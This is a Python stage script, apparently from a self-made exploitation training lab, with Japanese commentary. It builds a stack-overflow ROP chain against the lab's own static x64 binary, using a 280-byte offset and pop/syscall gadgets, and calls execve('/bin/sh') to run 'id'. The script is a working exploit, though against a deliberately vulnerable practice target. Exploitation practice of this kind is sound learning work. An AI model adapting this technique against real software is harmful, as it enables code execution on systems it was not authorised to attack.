"""静的リンク版（libc 無し）で syscall を直に組む（x64 / qemu 越し）。aarch64 の Lv20 と対（exploit_static.py の段階）。

題材は `hello_static`（`-static -no-pie -fno-stack-protector`）。libc.so が無いので
ret2libc も GOT 書き換えも `%s` のリークも使えない。代わりに libc.a のコードが
バイナリ内にあるので、`syscall` のガジェットはいくらでもある。ここでは
`gadgets.S` の `pop rdi / pop rsi / pop rdx / pop rax / syscall` を並べて
`execve("/bin/sh", ["/bin/sh", "-c", "id; echo STATIC_X64_OK"], NULL)` を叩く。

No PIE なのでリークは要らない。フレームは gdb ではなく `objdump` から読んだ:
`main` は `sub rsp, 0x110` で `buf` が `rbp-0x110` にあるので、`buf` →
保存 RIP は 272（保存 rbp）+ 8 = **280**。`read(0, buf, 512)` なので 512 バイトまで入る。

`checksec` はこのバイナリを canary=yes と報告するが、それは libc.a 側の関数が
`__stack_chk_fail` を参照しているため。`-fno-stack-protector` でビルドした
`main` のフレームにカナリアは無い（`objdump` の prologue に `fs:0x28` が無いことで確認）。

入力は `scanf` ではなく `read(2)` なので、空白バイトの制約は無い。

判定は「シェルの出力」= `id` の `uid=` と `STATIC_X64_OK`。ペイロードの echo では判定しない
（`write(1, buf, n)` がペイロードをそのまま返すため、echo を見ると偽陽性になる）。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_static"
OFF_RIP = 280            # buf + 272(保存 rbp) + 8


def main():
    elf = ELF(binary(BIN), checksec=False)
    g = lambda n: elf.symbols[n]

    if "gadget_syscall" not in elf.symbols or "argv_exec" not in elf.symbols:
        print("gadgets.S の Lv20 用シンボルが無い（make x64 をやり直す）")
        return 1

    chain = (
        p64(g("gadget_pop_rdi")) + p64(g("binsh_cmd"))
        + p64(g("gadget_pop_rsi")) + p64(g("argv_exec"))
        + p64(g("gadget_pop_rdx")) + p64(0)
        + p64(g("gadget_pop_rax")) + p64(59)          # __NR_execve
        + p64(g("gadget_syscall"))
    )
    payload = b"A" * OFF_RIP + chain

    print(f"main={g('main'):#x} binsh={g('binsh_cmd'):#x} argv={g('argv_exec'):#x} "
          f"syscall={g('gadget_syscall'):#x} payload={len(payload)}B")

    text, rc = send_and_collect(
        spawn(BIN, no_aslr=False), payload, timeout=6.0, block=False, send_raw=True
    )
    print(text.strip()[-300:])
    if "uid=" in text and "STATIC_X64_OK" in text:
        print(stage_marker(20))
        return 0
    print(f"失敗: rc={rc}")
    return 1


def run() -> bool:
    """段階を実行して成否を返す（T338）。"""
    return run_main(main)
